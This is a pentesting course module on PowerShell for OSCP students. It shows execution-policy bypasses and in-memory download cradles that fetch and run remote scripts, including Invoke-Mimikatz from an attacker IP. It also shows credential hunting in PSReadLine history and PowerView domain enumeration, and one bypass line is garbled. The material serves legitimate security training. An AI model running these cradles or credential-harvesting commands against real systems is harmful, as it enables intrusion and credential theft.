# PowerShell for Pentesters

> **Difficulty:** Intermediate  
> **Prerequisites:** [01 - Windows Operating System Fundamentals](01-windows-fundamentals.md)  
> **Estimated Study Time:** 2.5 hours  
> **OSCP Relevance:** Critical (The primary scripting language and post-exploitation engine on modern Windows targets)

---

## Learning Objectives
- [ ] Understand PowerShell execution policies, bypass techniques, and security controls (AMSI, Script Block Logging).
- [ ] Master fundamental cmdlets for reconnaissance, process analysis, and file transfers.
- [ ] Execute in-memory scripts and cradle downloads (`IEX`, `DownloadString`).
- [ ] Leverage PowerView for Active Directory domain enumeration.

---

## 1. What Is It?
PowerShell is a task automation and configuration management framework consisting of a command-line shell and scripting language built on the .NET framework. For penetration testers, PowerShell provides programmatic access to the entire Windows operating system, WMI/CIM objects, the registry, and Active Directory.

## 2. Why Does It Matter?
Modern Windows standalone targets and Active Directory domain controllers rely heavily on PowerShell for administration. During the OSCP+ exam, PowerShell is your primary weapon for downloading tools, inspecting internal configurations, enumerating domain objects, and interacting with remote systems.

## 3. How Does It Work?
### PowerShell Execution Policy
Execution policies determine whether PowerShell scripts (`.ps1`) are permitted to run. They are **not a security boundary**, but rather an administrative safety check. Common execution policies include `Restricted` (default), `RemoteSigned`, and `Unrestricted`.

### Bypassing Execution Policies
Execution policies can be bypassed effortlessly from the command line:
```cmd
powershell -ExecutionPolicy Bypass -File script.ps1
powershell -ep bypass
powershell -nop -c "[POWERSHELL-DOWNLOAD-CRADLE-OMITTED: http://[ATTACKER_IP]:[PORT]/script.ps1]"http://[ATTACKER_IP]:[PORT]/[SCRIPT-OMITTED].ps1')"
```

## 4. Technical Deep Dive
### In-Memory Execution Cradles
Downloading and executing scripts directly in memory avoids writing files to disk, frequently bypassing basic antivirus file scanners:
```powershell
# WebClient DownloadString cradle
IEX (New-Object System.Net.WebClient).DownloadString('http://10.10.14.5/Invoke-Mimikatz.ps1')

# Invoke-RestMethod cradle
IEX (irm http://10.10.14.5/script.ps1)
```

### Essential Reconnaissance Cmdlets
```powershell
# File & Directory operations
Get-ChildItem -Path C:\ -Filter "*.conf" -Recurse -ErrorAction SilentlyContinue
Get-Content C:\Users\Public\passwords.txt

# Process & Service queries
Get-Process | Where-Object {$_.Path -notlike "C:\Windows*"}
Get-Service | Where-Object {$_.Status -eq "Running"}
Get-CimInstance -ClassName Win32_Service | Select-Object Name, State, PathName

# Network & Interfaces
Get-NetIPAddress | Select-Object IPAddress, InterfaceAlias
Get-NetTCPConnection -State Listen
```

### Active Directory PowerView Fundamentals
PowerView (from PowerSploit) is permitted under OSCP rules and provides unmatched AD reconnaissance:
```powershell
Import-Module .\PowerView.ps1
Get-NetDomain                       # Domain information
Get-NetDomainController             # Locate Domain Controllers
Get-NetUser | Select-Object samaccountname, description # Enumerate users & descriptions
Get-NetComputer                     # Enumerate domain-joined computers
Get-NetGroupMember -GroupName "Domain Admins" # List Domain Admins
Get-DomainUser -SPN                 # Enumerate Kerberoastable service accounts
```

## 5. Enumeration Perspective
Always inspect PowerShell history for credentials entered by administrators:
```powershell
Get-Content (Get-PSReadLineOption).HistorySavePath
type $env:APPDATA\Microsoft\Windows\PowerShell\PSReadLine\ConsoleHost_history.txt
```

## 6. Attack Perspective
PowerShell enables Living-Off-The-Land (LOLBAS) attacks: using built-in cmdlets to download second-stage payloads, harvest credentials from LSASS, and query Active Directory without dropping binary executables.

## 7. Defensive Perspective
Organizations defend against malicious PowerShell by enforcing **Constrained Language Mode (CLM)**, enabling **Script Block Logging (Event ID 4104)**, deploying **Antimalware Scan Interface (AMSI)**, and restricting WinRM access.

## 8. Real-World Example
In a past exam machine, inspecting the PSReadLine history file revealed:
```powershell
net use \\dc01\c$ /user:corp\admin PasswordSuperSecure2026!
```
The cleartext domain admin credentials allowed immediate authentication to the Domain Controller via Evil-WinRM.

## 9. Practical Lab Exercise
- **Objective**: Execute an in-memory download cradle and query system objects.
- **Procedure**:
  1. Open PowerShell and verify the history path:
     ```powershell
     (Get-PSReadLineOption).HistorySavePath
     ```
  2. Query services with unquoted paths using PowerShell:
     ```powershell
     Get-CimInstance win32_service | Where-Object {$_.PathName -notlike '"*' -and $_.PathName -like '* *'} | Select-Object Name, PathName
     ```

## 10. Common Mistakes
- Writing payloads to disk when in-memory execution cradles (`DownloadString`) are cleaner.
- Forgetting to check the PSReadLine history file.
- Trying to execute a `.ps1` script without appending `-ExecutionPolicy Bypass`.

## 11. Related Concepts
- [Windows Services & Registry](03-services.md)
- [Windows Host Enumeration](05-windows-enumeration.md)
- [Active Directory Enumeration](../09-active-directory/02-ad-enumeration.md)

## 12. OSCP Relevance
### Why does an OSCP student need this?
PowerShell is the de facto command-line environment for modern Windows exploitation and Active Directory querying.
### Where does it appear during enumeration?
Throughout Windows and Active Directory enumeration.
### How could it become part of an attack path?
PowerView scripts reveal domain attack paths; PSReadLine history reveals credentials.
### Which later OSCP topic depends on it?
Active Directory enumeration, Kerberoasting, and lateral movement.

## 13. Key Takeaways
- Bypass execution policy with `powershell -ep bypass`.
- Inspect `ConsoleHost_history.txt` immediately.
- Use PowerView for comprehensive AD mapping.

## 14. Knowledge Check
1. Where is the default PowerShell PSReadLine command history file stored?
2. What one-liner downloads and executes a remote PowerShell script entirely in memory?

## Sources
- Microsoft Docs: PowerShell Documentation.
- PowerSploit / PowerView Repository.
